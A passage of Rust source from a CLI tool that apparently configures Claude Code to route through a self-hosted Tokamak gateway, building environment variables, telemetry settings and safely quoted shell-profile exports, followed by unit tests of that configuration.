        return ClaudeEnvPlan {
            mode: ClaudeMode::Native,
            env: IndexMap::new(),
            claude_settings_env: IndexMap::new(),
            unset_env: merge_unset_env(
                tokamak_claude_env_keys()
                    .into_iter()
                    .map(String::from)
                    .collect(),
                &CLAUDE_OTEL_ENV_KEYS,
            ),
            models: None,
            context_window: None,
            compact_pct: None,
            context_source: ClaudeContextSource::None,
            claude_settings: None,
        };
    };

    // A saved default (including one selected during auth) is not consent to
    // replace Claude Code's model selection on an ordinary router launch.
    let pin_models = mode == ClaudeMode::TokamakModels;
    let models = if pin_models {
        resolve_claude_models(config)
    } else {
        ClaudeResolvedModels::default()
    };
    let context_window = pin_models
        .then(|| get_claude_context_window(config, &models.opus_model))
        .flatten();
    let compact_pct =
        pin_models.then(|| config.auto_compact_pct.unwrap_or(DEFAULT_AUTO_COMPACT_PCT));
    let mut env: IndexMap<String, String> = IndexMap::from([
        (
            "ANTHROPIC_BASE_URL".to_string(),
            config.api_endpoint.clone(),
        ),
        ("ANTHROPIC_AUTH_TOKEN".to_string(), config.api_key.clone()),
        // Client label and launch id on every inference request; the same id
        // is on the telemetry exports below, which is how Insights joins them.
        (
            "ANTHROPIC_CUSTOM_HEADERS".to_string(),
            crate::launch::telemetry::anthropic_custom_headers("claude-code", None),
        ),
        // Let Claude Code populate /model from the Tokamak catalog instead of
        // its built-in model list. It reads {ANTHROPIC_BASE_URL}/v1/models and
        // takes each row's id, display_name and description, so the picker shows
        // what this deployment actually serves without Tokamak pinning or
        // hardcoding any model id. Needs ANTHROPIC_BASE_URL set to a non
        // first-party host and a bearer token, which a routed launch always has.
        (
            "CLAUDE_CODE_ENABLE_GATEWAY_MODEL_DISCOVERY".to_string(),
            "1".to_string(),
        ),
        (
            "API_TIMEOUT_MS".to_string(),
            config
                .claude_timeout_ms
                .unwrap_or(DEFAULT_CLAUDE_TIMEOUT_MS)
                .to_string(),
        ),
    ]);
    // Gateway hint headers on every request: x-claude-code-request-class
    // (main or subagent), -agent-id, -agent-type, -prompt-id (shared by a turn
    // and its subagent calls) and -prev-tool-durations. Tokamak can attribute
    // a subagent's requests to its turn and tell a client retry from a new
    // prompt without reading the body. Headers only: the body is unchanged.
    env.insert(
        GATEWAY_HINT_HEADERS_ENV.to_string(),
        operator_value_or(GATEWAY_HINT_HEADERS_ENV, "1", lookup),
    );
    if let Some(pct) = compact_pct {
        env.insert(
            "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE".to_string(),
            pct.to_string(),
        );
    }
    // Pin Claude Code to the configured self-hosted model(s) so requests route to
    // the right model through the proxy instead of Claude Code's built-in default.
    let model_env = build_tokamak_model_env(&claude_code_model_ids(config, &models));
    for (key, value) in &model_env {
        env.insert(key.clone(), value.clone());
    }
    // Tool search: Claude Code turns it off whenever ANTHROPIC_BASE_URL is not
    // Anthropic's, so every MCP tool definition is resent on every turn.
    // Tokamak's Claude path forwards the tool_reference blocks it needs, so it
    // is turned back on where the session's models are all Claude models: an
    // unpinned launch (discovery offers only Claude rows) or pinned models
    // discovery covers. A catalog model behind another dialect keeps Claude
    // Code's default, since its upstream may not accept deferred tools.
    if tool_search_supported(pin_models, &models) {
        env.insert(
            TOOL_SEARCH_ENV.to_string(),
            operator_value_or(TOOL_SEARCH_ENV, "true", lookup),
        );
    }
    let claude_settings_env: IndexMap<String, String> = IndexMap::from([(
        "CLAUDE_CODE_ATTRIBUTION_HEADER".to_string(),
        "0".to_string(),
    )]);
    // Self-hosted models aren't in Claude Code's known/available list. Disable
    // availability enforcement so a configured `availableModels` allowlist can't
    // reject or silently substitute the self-hosted model with a default tier
    // model (e.g. opus). Harmless on versions predating the setting.
    let mut claude_settings = Map::new();
    if pin_models {
        claude_settings.insert("enforceAvailableModels".to_string(), Value::Bool(false));
    }
    claude_settings.extend(prompt_cache_ttl_settings(config));

    // The saved opt-in, or the operator's own `1`/`true` in the launching shell.
    // The shell form is the only way to opt in under the
    // TOKAMAK_API_KEY + TOKAMAK_BASE_URL bypass, which has no saved file.
    let operator_opt_in = lookup("CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC")
        .is_some_and(|value| matches!(value.trim(), "1" | "true"));
    if config.claude_disable_nonessential_traffic.unwrap_or(false) || operator_opt_in {
        env.insert(
            "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC".to_string(),
            "1".to_string(),
        );
    }
    if config.claude_disable_experimental_betas.unwrap_or(false) {
        env.insert(
            "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS".to_string(),
            "1".to_string(),
        );
    }
    if let Some(window) = context_window {
        env.insert(
            "CLAUDE_CODE_AUTO_COMPACT_WINDOW".to_string(),
            window.to_string(),
        );
    }

    // Set OTEL env vars for telemetry capture. This sends Claude Code's
    // structured telemetry (logs + spans) to the server so usage is recorded
    // without capturing raw request bodies.
    let user_id = config.user_id.clone().filter(|id| has_value(id));
    if let Some(user_id) = &user_id {
        env.insert("CLAUDE_CODE_ENABLE_TELEMETRY".to_string(), "1".to_string());
        for (key, value) in build_otel_exporter_env(
            &config.api_endpoint,
            user_id,
            &crate::launch::telemetry::otlp_headers(&config.api_key, "claude-code"),
        ) {
            env.insert(key, value);
        }
    }

    // Clear only the model keys we did NOT pin above, so stale values from the
    // user's shell can't leak in for any tier left unset (e.g. when the config
    // has no default model at all).
    let unpinned_model_keys: Vec<&str> = TOKAMAK_CLAUDE_MODEL_ENV_KEYS
        .iter()
        .copied()
        .filter(|key| !model_env.contains_key(*key))
        .collect();
    let mut unset_env = merge_unset_env(
        NATIVE_CLAUDE_AUTH_ENV_KEYS
            .iter()
            .map(|k| k.to_string())
            .collect(),
        &unpinned_model_keys,
    );
    // Bearer auth is sufficient for the gateway. Setting both auth variables
    // triggers Claude Code's conflicting-credentials warning.
    unset_env.push("ANTHROPIC_API_KEY".to_string());
    for key in [
        "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC",
        "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS",
    ] {
        if !env.contains_key(key) {
            unset_env.push(key.to_string());
        }
    }
    if context_window.is_none() {
        unset_env.push("CLAUDE_CODE_AUTO_COMPACT_WINDOW".to_string());
    }
    if compact_pct.is_none() {
        unset_env.push("CLAUDE_AUTOCOMPACT_PCT_OVERRIDE".to_string());
    }

    let stale_otel: Vec<&str> = CLAUDE_OTEL_ENV_KEYS
        .iter()
        .copied()
        .filter(|key| !env.contains_key(*key))
        .collect();
    ClaudeEnvPlan {
        mode,
        env,
        claude_settings_env,
        claude_settings: Some(claude_settings),
        // Model keys are pinned in `env` above; unset_env only clears
        // native-auth keys plus any model tiers we couldn't resolve. When
        // telemetry is disabled, also unset any OTEL vars the user's shell may
        // have set so stale endpoints don't leak in.
        unset_env: if user_id.is_some() {
            merge_unset_env(unset_env, &stale_otel)
        } else {
            merge_unset_env(unset_env, &CLAUDE_OTEL_ENV_KEYS)
        },
        context_window,
        compact_pct,
        context_source: if pin_models {
            get_claude_context_source(config, &models.opus_model)
        } else {
            ClaudeContextSource::None
        },
        models: pin_models.then_some(models),
    }
}

fn set_env_value(
    env: &mut IndexMap<String, String>,
    unset_env: &mut Vec<String>,
    key: &str,
    value: String,
) {
    env.insert(key.to_string(), value);
    unset_env.retain(|k| k != key);
}

fn clear_env_value(env: &mut IndexMap<String, String>, unset_env: &mut Vec<String>, key: &str) {
    env.shift_remove(key);
    if !unset_env.iter().any(|k| k == key) {
        unset_env.push(key.to_string());
    }
}

pub fn apply_claude_env_overrides(
    plan: ClaudeEnvPlan,
    overrides: &ClaudeAdvancedEnvOverrides,
) -> ClaudeEnvPlan {
    if plan.mode == ClaudeMode::Native {
        return plan;
    }

    let mut env = plan.env.clone();
    let mut claude_settings_env = plan.claude_settings_env.clone();
    let mut unset_env = plan.unset_env.clone();
    let mut context_window = plan.context_window;
    let mut compact_pct = plan.compact_pct;
    let mut context_source = plan.context_source;

    if let Some(timeout) = &overrides.timeout_ms {
        match timeout {
            None => clear_env_value(&mut env, &mut unset_env, "API_TIMEOUT_MS"),
            Some(value) => set_env_value(
                &mut env,
                &mut unset_env,
                "API_TIMEOUT_MS",
                value.to_string(),
            ),
        }
    }

    if let Some(pct) = overrides
        .compact_pct
        .as_ref()
        .filter(|_| plan.mode == ClaudeMode::TokamakModels)
    {
        compact_pct = *pct;
        match pct {
            None => clear_env_value(&mut env, &mut unset_env, "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE"),
            Some(value) => set_env_value(
                &mut env,
                &mut unset_env,
                "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE",
                value.to_string(),
            ),
        }
    }

    if let Some(window) = overrides
        .auto_compact_window
        .as_ref()
        .filter(|_| plan.mode == ClaudeMode::TokamakModels)
    {
        context_window = *window;
        match window {
            None => {
                context_source = ClaudeContextSource::None;
                clear_env_value(&mut env, &mut unset_env, "CLAUDE_CODE_AUTO_COMPACT_WINDOW");
            }
            Some(value) => {
                context_source = ClaudeContextSource::Override;
                set_env_value(
                    &mut env,
                    &mut unset_env,
                    "CLAUDE_CODE_AUTO_COMPACT_WINDOW",
                    value.to_string(),
                );
            }
        }
    }

    if let Some(disable) = overrides.disable_nonessential_traffic {
        if disable {
            set_env_value(
                &mut env,
                &mut unset_env,
                "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC",
                "1".to_string(),
            );
        } else {
            clear_env_value(
                &mut env,
                &mut unset_env,
                "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC",
            );
        }
    }

    if let Some(disable) = overrides.disable_experimental_betas {
        if disable {
            set_env_value(
                &mut env,
                &mut unset_env,
                "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS",
                "1".to_string(),
            );
        } else {
            clear_env_value(
                &mut env,
                &mut unset_env,
                "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS",
            );
        }
    }

    if let Some(header) = overrides.attribution_header {
        claude_settings_env.insert(
            "CLAUDE_CODE_ATTRIBUTION_HEADER".to_string(),
            header.to_string(),
        );
    }

    ClaudeEnvPlan {
        env,
        claude_settings_env,
        unset_env: unique_values(unset_env),
        context_window,
        compact_pct,
        context_source,
        ..plan
    }
}

pub const VALID_AGENT_TYPES: [&str; 6] =
    ["minimax", "claude", "codex", "research", "preview", "qa"];

pub fn get_agent_type_default_models(agent_type: &str) -> Option<ClaudeResolvedModels> {
    let all = |model: &str| ClaudeResolvedModels {
        default_model: model.to_string(),
        opus_model: model.to_string(),
        sonnet_model: model.to_string(),
        haiku_model: model.to_string(),
        subagent_model: model.to_string(),
    };
    match agent_type {
        "minimax" | "research" | "preview" | "qa" => Some(all("minimaxai/minimax-m2.7")),
        // Claude and Codex use their own model selection by default.
        _ => None,
    }
}

/// Quote a value for a POSIX shell (bash/zsh/sh): wrap in single quotes and
/// close-escape-reopen any embedded single quote. Nothing inside a POSIX
/// single-quoted string is special, so this is total — there is no input that
/// escapes it.
fn posix_single_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\\''"))
}

/// Same for fish, whose single-quoted strings differ from POSIX in one way:
/// backslash and single quote are the two characters it still honours, both
/// escaped with a backslash.
fn fish_single_quote(value: &str) -> String {
    format!("'{}'", value.replace('\\', "\\\\").replace('\'', "\\'"))
}

/// Quote for whichever shell the profile belongs to.
pub fn shell_quote_for(shell_name: &str, value: &str) -> String {
    if shell_name == "fish" {
        fish_single_quote(value)
    } else {
        posix_single_quote(value)
    }
}

pub fn build_claude_shell_exports(
    mode: ClaudeMode,
    config: &TokamakConfig,
    shell_name: &str,
    token_expression: &str,
) -> Vec<String> {
    let mut plan = build_claude_env_plan(mode, Some(config));
    // The `[1m]` marker is a Claude Code convention, and only the pinned
    // Claude Code build is known to strip it before the request leaves the
    // client. A shell profile is inherited by every process the user starts
    // (SDKs, curl scripts, an unpinned Claude Code), and the gateway rejects
    // the tagged spelling, so the persisted exports carry the catalog id.
    // The spawned-session env from `tokamak launch claude` keeps the marker.
    for key in TOKAMAK_CLAUDE_MODEL_ENV_KEYS {
        if let Some(value) = plan.env.get_mut(key) {
            // Only a value that actually carries the marker is rewritten;
            // everything else keeps its bytes, whitespace included.
            let trimmed = value.trim();
            let stripped = catalog_model_id(trimmed);
            if stripped != trimmed {
                *value = stripped.to_string();
            }
        }
    }
    let plan = plan;
    let mut statements = Vec::new();

    for key in &plan.unset_env {
        if shell_name == "fish" {
            statements.push(format!("set -e {key}"));
        } else {
            statements.push(format!("unset {key}"));
        }
    }

    for (key, value) in &plan.env {
        // Every value here is quoted, not interpolated. These statements are
        // appended to ~/.bashrc / ~/.zshrc / config.fish, so they are re-read
        // by every new shell — and the values are not all ours to trust:
        // ANTHROPIC_BASE_URL is config.api_endpoint, and the model ids come
        // verbatim from whatever /v1/models returned (auth.rs takes
        // model["id"] as-is, and --api-url lets a caller choose that server).
        // The TS original rendered these as "{value}", where a model id
        // containing a double quote could close the string and run the rest as
        // shell code on every new terminal. Single-quoting is total, so no
        // model id can do anything but be a model id.
        //
        // token_expression is our own literal — a jq command substitution that
        // has to stay unquoted to execute.
        let rendered = if key == "ANTHROPIC_AUTH_TOKEN" || key == "ANTHROPIC_API_KEY" {
            token_expression.to_string()
        } else if shell_name == "fish" {
            fish_single_quote(value)
        } else {
            posix_single_quote(value)
        };
        if shell_name == "fish" {
            statements.push(format!("set -gx {key} {rendered}"));
        } else {
            statements.push(format!("export {key}={rendered}"));
        }
    }

    statements
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn listing_windows_are_keyed_by_the_catalog_id_behind_an_alias() {
        let payload = serde_json::json!({"data": [
            {"id": "anthropic/claude-opus-5-5[1m]", "context_length": 1_000_000},
            {"id": "openai/gpt-5-4", "context_length": 400_000},
            {"id": "acme/no-window"},
        ]});
        let windows = listing_context_windows(&payload);
        assert_eq!(
            windows.get("anthropic/claude-opus-5-5[1m]"),
            Some(&1_000_000)
        );
        assert_eq!(windows.get("anthropic/claude-opus-5-5"), Some(&1_000_000));
        assert_eq!(windows.get("openai/gpt-5-4"), Some(&400_000));
        assert!(!windows.contains_key("acme/no-window"));
    }

    #[test]
    fn a_plainly_listed_row_beats_an_alias_that_strips_to_the_same_id() {
        let payload = serde_json::json!({"data": [
            {"id": "anthropic/claude-sonnet-5[1m]", "context_length": 1_000_000},
            {"id": "anthropic/claude-sonnet-5", "context_length": 200_000},
        ]});
        let windows = listing_context_windows(&payload);
        assert_eq!(windows.get("anthropic/claude-sonnet-5"), Some(&200_000));
        assert_eq!(
            windows.get("anthropic/claude-sonnet-5[1m]"),
            Some(&1_000_000)
        );
        // And the other order.
        let payload = serde_json::json!({"data": [
            {"id": "anthropic/claude-sonnet-5", "context_length": 200_000},
            {"id": "anthropic/claude-sonnet-5[1m]", "context_length": 1_000_000},
        ]});
        assert_eq!(
            listing_context_windows(&payload).get("anthropic/claude-sonnet-5"),
            Some(&200_000)
        );
    }
    use crate::testutil::{json, serve};
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;

    fn make_config() -> TokamakConfig {
        TokamakConfig {
            config_version: Some(3),
            api_endpoint: "https://gateway.example.com".to_string(),
            api_key: "tok_test_key".to_string(),
            default_model: "minimaxai/minimax-m2.1".to_string(),
            opus_model: Some("minimaxai/minimax-m2.1".to_string()),
            sonnet_model: Some("minimaxai/minimax-m2.1".to_string()),
            haiku_model: Some("minimaxai/minimax-m2.1".to_string()),
            claude_subagent_model: Some("minimaxai/minimax-m2.1".to_string()),
            claude_timeout_ms: Some(3_000_000),
            claude_disable_nonessential_traffic: Some(true),
            claude_disable_experimental_betas: Some(true),
            auto_compact_pct: Some(80),
            email: "user@example.com".to_string(),
            logging_enabled: true,
            created_at: crate::config::now_iso(),
            ..Default::default()
        }
    }

    #[test]
    fn default_launch_preserves_features_and_clears_competing_routes() {
        let config = TokamakConfig {
            api_endpoint: "https://api.example.test".into(),
            api_key: "fixture".into(),
            user_id: Some("42".into()),
            ..Default::default()
        };
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&config));
        for key in [
            "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC",
            "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS",
            "CLAUDE_CODE_USE_BEDROCK",
            "OTEL_EXPORTER_OTLP_LOGS_ENDPOINT",
        ] {
            assert!(!plan.env.contains_key(key));
            assert!(plan.unset_env.iter().any(|item| item == key), "{key}");
        }
        assert_eq!(plan.env["CLAUDE_CODE_ENABLE_TELEMETRY"], "1");
        assert_eq!(plan.env["ANTHROPIC_AUTH_TOKEN"], "fixture");
    }

    // The 1h prompt cache is an explicit opt-in. A default
    // launch writes no TTL at all, so Claude Code keeps its own 5m default on
    // an API key; an opted-in launch caches the main loop for 1h and pins the
    // subagents to 5m, in the per-run settings file rather than the env.
    #[test]
    fn prompt_cache_1h_is_opt_in_and_keeps_subagents_at_five_minutes() {
        for opted in [None, Some(false)] {
            let config = TokamakConfig {
                claude_prompt_cache_1h: opted,
                ..make_config()
            };
            for mode in [ClaudeMode::Tokamak, ClaudeMode::TokamakModels] {
                let plan = build_claude_env_plan(mode, Some(&config));
                let settings = plan.claude_settings.unwrap();
                assert!(
                    !settings.contains_key("promptCacheTtl"),
                    "{opted:?} {mode:?}"
                );
                assert!(!settings.contains_key("subagentPromptCacheTtl"));
                assert!(!plan.env.contains_key("CLAUDE_CODE_PROMPT_CACHE_TTL"));
                assert!(!plan.env.contains_key("ENABLE_PROMPT_CACHING_1H"));
            }
        }

        let config = TokamakConfig {
            claude_prompt_cache_1h: Some(true),
            ..make_config()
        };
        for mode in [ClaudeMode::Tokamak, ClaudeMode::TokamakModels] {
            let plan = build_claude_env_plan(mode, Some(&config));
            let settings = plan.claude_settings.clone().unwrap();
            assert_eq!(settings["promptCacheTtl"], "1h", "{mode:?}");
            assert_eq!(settings["subagentPromptCacheTtl"], "5m", "{mode:?}");
            // ENABLE_PROMPT_CACHING_1H would move the subagents to 1h too.
            assert!(!plan.env.contains_key("ENABLE_PROMPT_CACHING_1H"));
            assert!(!plan.env.contains_key("CLAUDE_CODE_PROMPT_CACHE_TTL"));
        }
        // Native launches use the client's own configuration unchanged.
        let native = build_claude_env_plan(ClaudeMode::Native, Some(&config));
        assert!(native.claude_settings.is_none());
    }

    #[test]
    fn prompt_cache_1h_reaches_the_per_run_settings_file() {
        let config = TokamakConfig {
            claude_prompt_cache_1h: Some(true),
            ..make_config()
        };
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&config));
        let launch = crate::claude::settings::prepare(
            &plan.env,
            &plan.unset_env,
            plan.claude_settings.as_ref().unwrap(),
            &[],
        )
        .unwrap();
        assert_eq!(launch.args[0], "--settings");
        let written: Value =
            serde_json::from_slice(&std::fs::read(&launch.args[1]).unwrap()).unwrap();
        assert_eq!(written["promptCacheTtl"], "1h");
        assert_eq!(written["subagentPromptCacheTtl"], "5m");
    }

    #[test]
    fn routed_launches_send_gateway_hint_headers_and_native_ones_do_not() {
        let config = TokamakConfig {
            api_endpoint: "https://api.example.test".into(),
            api_key: "fixture".into(),
            ..Default::default()
        };
        for mode in [ClaudeMode::Tokamak, ClaudeMode::TokamakModels] {
            let plan = build_claude_env_plan(mode, Some(&config));
            assert_eq!(plan.env[GATEWAY_HINT_HEADERS_ENV], "1", "{mode:?}");
        }
        let native = build_claude_env_plan(ClaudeMode::Native, Some(&config));
        assert!(!native.env.contains_key(GATEWAY_HINT_HEADERS_ENV));
        // A native launch leaves the operator's own setting alone.
        assert!(!native
            .unset_env
            .iter()
            .any(|k| k == GATEWAY_HINT_HEADERS_ENV));
    }

    #[test]
    fn tool_search_is_on_where_every_session_model_is_a_claude_model() {
        let base = TokamakConfig {
            api_endpoint: "https://api.example.test".into(),
            api_key: "fixture".into(),
            ..Default::default()
        };
        // Unpinned: Claude Code picks from discovered Claude rows only.
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&base));
        assert_eq!(plan.env[TOOL_SEARCH_ENV], "true");

        let pinned = |model: &str| TokamakConfig {
            default_model: model.into(),
            ..base.clone()
        };
        let plan = build_claude_env_plan(
            ClaudeMode::TokamakModels,
            Some(&pinned("anthropic/claude-sonnet-5")),
        );
        assert_eq!(plan.env[TOOL_SEARCH_ENV], "true");
        for model in ["minimaxai/minimax-m2.7", "openai/gpt-5-4"] {
            let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&pinned(model)));
            assert!(!plan.env.contains_key(TOOL_SEARCH_ENV), "{model}");
        }
        // A Claude default with a non-Claude subagent tier is mixed: off.
        let mixed = TokamakConfig {
            claude_subagent_model: Some("minimaxai/minimax-m2.7".into()),
            ..pinned("anthropic/claude-sonnet-5")
        };
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&mixed));
        assert!(!plan.env.contains_key(TOOL_SEARCH_ENV));

        let native = build_claude_env_plan(ClaudeMode::Native, Some(&base));
        assert!(!native.env.contains_key(TOOL_SEARCH_ENV));
        assert!(!native.unset_env.iter().any(|k| k == TOOL_SEARCH_ENV));
    }

    #[test]
    fn an_operators_nonessential_traffic_opt_in_reaches_the_session() {
        let mut config = make_config();
        config.claude_disable_nonessential_traffic = Some(false);
        let flag = "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC";
        let plan_with = |value: Option<&'static str>| {
            build_claude_env_plan_with(ClaudeMode::TokamakModels, Some(&config), &move |key| {
                (key == flag).then(|| value.map(str::to_string)).flatten()
            })
        };
        assert_eq!(plan_with(Some("1")).env[flag], "1");
        assert_eq!(plan_with(Some("true")).env[flag], "1");
        assert!(!plan_with(Some("0")).env.contains_key(flag));
        assert!(!plan_with(None).env.contains_key(flag));
    }

    #[test]
    fn an_operators_explicit_switch_value_is_kept() {
        let set = |value: &'static str| move |_: &str| Some(value.to_string());
        assert_eq!(
            operator_value_or(GATEWAY_HINT_HEADERS_ENV, "1", &set("0")),
            "0"
        );
        assert_eq!(
            operator_value_or(GATEWAY_HINT_HEADERS_ENV, "1", &set("  ")),
            "1"
        );
        assert_eq!(
            operator_value_or(GATEWAY_HINT_HEADERS_ENV, "1", &|_| None),
            "1"
        );
    }

    #[test]
    fn ordinary_router_launch_leaves_claude_pool_models_unpinned() {
        // Simulate a user who previously configured every tier for Tokamak.
        let mut config = make_config();
        config.set_model_metadata(
            "minimaxai/minimax-m2.1",
            &ClaudeModelMetadata {
                context_length: Some(200_000),
                ..Default::default()
            },
        );
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&config));
        assert_eq!(plan.env["ANTHROPIC_BASE_URL"], config.api_endpoint);
        assert_eq!(plan.env["ANTHROPIC_AUTH_TOKEN"], config.api_key);
        assert!(!plan.env.contains_key("ANTHROPIC_API_KEY"));
        for key in TOKAMAK_CLAUDE_MODEL_ENV_KEYS {
            assert!(!plan.env.contains_key(key), "unexpected override: {key}");
            assert!(plan.unset_env.iter().any(|k| k == key), "stale {key}");
        }
        assert!(plan.models.is_none());
        assert_eq!(plan.context_window, None);
        assert_eq!(plan.context_source, ClaudeContextSource::None);
        assert_eq!(plan.compact_pct, None);
        assert!(!plan.env.contains_key("CLAUDE_AUTOCOMPACT_PCT_OVERRIDE"));
        assert!(plan
            .unset_env
            .iter()
            .any(|k| k == "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE"));
        assert!(!plan.env.contains_key("CLAUDE_CODE_AUTO_COMPACT_WINDOW"));
        assert!(plan
            .unset_env
            .iter()
            .any(|k| k == "CLAUDE_CODE_AUTO_COMPACT_WINDOW"));
        assert!(plan.unset_env.iter().any(|k| k == "ANTHROPIC_API_KEY"));
        assert!(plan.claude_settings.unwrap().is_empty());
        assert_eq!(config.default_model, "minimaxai/minimax-m2.1");
    }

    #[test]
    fn ordinary_shell_setup_clears_saved_model_and_conflicting_auth_overrides() {
        for shell in ["bash", "zsh", "fish"] {
            let lines = build_claude_shell_exports(
                ClaudeMode::Tokamak,
                &make_config(),
                shell,
                "TOKEN_EXPR",
            );
            let unset = if shell == "fish" { "set -e" } else { "unset" };
            for key in TOKAMAK_CLAUDE_MODEL_ENV_KEYS.into_iter().chain([
                "ANTHROPIC_API_KEY",
                "CLAUDE_CODE_AUTO_COMPACT_WINDOW",
                "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE",
            ]) {
                assert!(lines.contains(&format!("{unset} {key}")));
            }
            assert!(!lines.iter().any(|line| line.contains("minimax")));
            assert_eq!(
                lines
                    .iter()
                    .filter(|line| line.contains("TOKEN_EXPR"))
                    .count(),
                1
            );
        }
    }

    #[test]
    fn pins_the_configured_self_hosted_model_in_tokamak_proxy_mode() {
        let config = make_config();
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));

        assert_eq!(plan.mode, ClaudeMode::TokamakModels);
        assert_eq!(plan.env["ANTHROPIC_BASE_URL"], config.api_endpoint);
        assert_eq!(plan.env["ANTHROPIC_AUTH_TOKEN"], config.api_key);
        assert!(!plan.env.contains_key("ANTHROPIC_API_KEY"));
        // The self-hosted model must be requested by name on every tier (and
        // subagents), otherwise Claude Code sends its built-in default (opus)
        // to the proxy, which can't serve it.
        assert_eq!(plan.env["ANTHROPIC_MODEL"], "minimaxai/minimax-m2.1");
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_MODEL"],
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_OPUS_MODEL"],
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_SONNET_MODEL"],
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_HAIKU_MODEL"],
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(
            plan.env["CLAUDE_CODE_SUBAGENT_MODEL"],
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(
            plan.env["ANTHROPIC_CUSTOM_MODEL_OPTION"],
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(
            plan.env["ANTHROPIC_CUSTOM_MODEL_OPTION_NAME"],
            "minimaxai/minimax-m2.1"
        );
        let settings = plan.claude_settings.unwrap();
        assert_eq!(settings["enforceAvailableModels"], Value::Bool(false));
        assert_eq!(plan.env["API_TIMEOUT_MS"], "3000000");
        assert_eq!(plan.env["CLAUDE_AUTOCOMPACT_PCT_OVERRIDE"], "80");
        assert_eq!(plan.env["CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC"], "1");
        assert_eq!(plan.env["CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS"], "1");
        assert_eq!(plan.env["CLAUDE_CODE_AUTO_COMPACT_WINDOW"], "200000");
        assert_eq!(
            plan.claude_settings_env["CLAUDE_CODE_ATTRIBUTION_HEADER"],
            "0"
        );
        assert_eq!(plan.context_window, Some(200_000));
        assert_eq!(plan.context_source, ClaudeContextSource::Builtin);
        // Model keys are pinned in env, so they are no longer unset; only
        // native auth (and OTEL when telemetry is off) remain cleared.
        let mut expected: Vec<String> = NATIVE_CLAUDE_AUTH_ENV_KEYS
            .iter()
            .map(|k| k.to_string())
            .collect();
        expected.push("ANTHROPIC_API_KEY".to_string());
        expected.extend(CLAUDE_OTEL_ENV_KEYS.iter().map(|k| k.to_string()));
        assert_eq!(plan.unset_env, expected);
    }

    #[test]
    fn clears_model_tiers_it_cannot_resolve_in_tokamak_proxy_mode() {
        let mut config = make_config();
        config.default_model = String::new();
        config.opus_model = Some(String::new());
        config.sonnet_model = Some(String::new());
        config.haiku_model = Some(String::new());
        config.claude_subagent_model = Some(String::new());
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));

        assert!(!plan.env.contains_key("ANTHROPIC_MODEL"));
        assert!(!plan.env.contains_key("CLAUDE_CODE_SUBAGENT_MODEL"));
        // With nothing to pin, every model key is unset so stale shell values
        // can't leak into the agent.
        let mut expected: Vec<String> = NATIVE_CLAUDE_AUTH_ENV_KEYS
            .iter()
            .map(|k| k.to_string())
            .collect();
        expected.extend(TOKAMAK_CLAUDE_MODEL_ENV_KEYS.iter().map(|k| k.to_string()));
        expected.push("ANTHROPIC_API_KEY".to_string());
        expected.push("CLAUDE_CODE_AUTO_COMPACT_WINDOW".to_string());
        expected.extend(CLAUDE_OTEL_ENV_KEYS.iter().map(|k| k.to_string()));
        assert_eq!(plan.unset_env, expected);
    }

    #[test]
    fn model_discovery_is_enabled_on_every_routed_launch_and_stripped_natively() {
        for mode in [ClaudeMode::Tokamak, ClaudeMode::TokamakModels] {
            let plan = build_claude_env_plan(mode, Some(&make_config()));
            assert_eq!(
                plan.env["CLAUDE_CODE_ENABLE_GATEWAY_MODEL_DISCOVERY"], "1",
                "{mode:?} must let Claude Code read /model from the catalog"
            );
        }
        let native = build_claude_env_plan(ClaudeMode::Native, None);
        assert!(!native
            .env
            .contains_key("CLAUDE_CODE_ENABLE_GATEWAY_MODEL_DISCOVERY"));
        assert!(native
            .unset_env
            .iter()
            .any(|k| k == "CLAUDE_CODE_ENABLE_GATEWAY_MODEL_DISCOVERY"));
    }

    #[test]
    fn discovery_covers_only_the_ids_claude_code_keeps() {
        // Mirrors Claude Code's own filter over the rows /v1/models returns:
        // `data.filter(m => /(claude|anthropic)/i.test(m.id))`. Anything it
        // drops never reaches the picker, so build_tokamak_model_env has to pin
        // that model's tiers by hand instead of leaving them to the catalog.
        for id in [
            "anthropic/claude-opus-5",
            "claude-sonnet-5",
            "Anthropic/Some-Model",
            // Unanchored: the pattern is tested against the id anywhere in it,
            // not as a prefix. These are the cases that tell a substring test
            // apart from a stricter one, and a drift either way breaks here.
            "ANTHROPIC/CLAUDE-OPUS-5",
            "my-org/anthropic-hosted-llama",
            "vendor/serves-claude-too",
        ] {
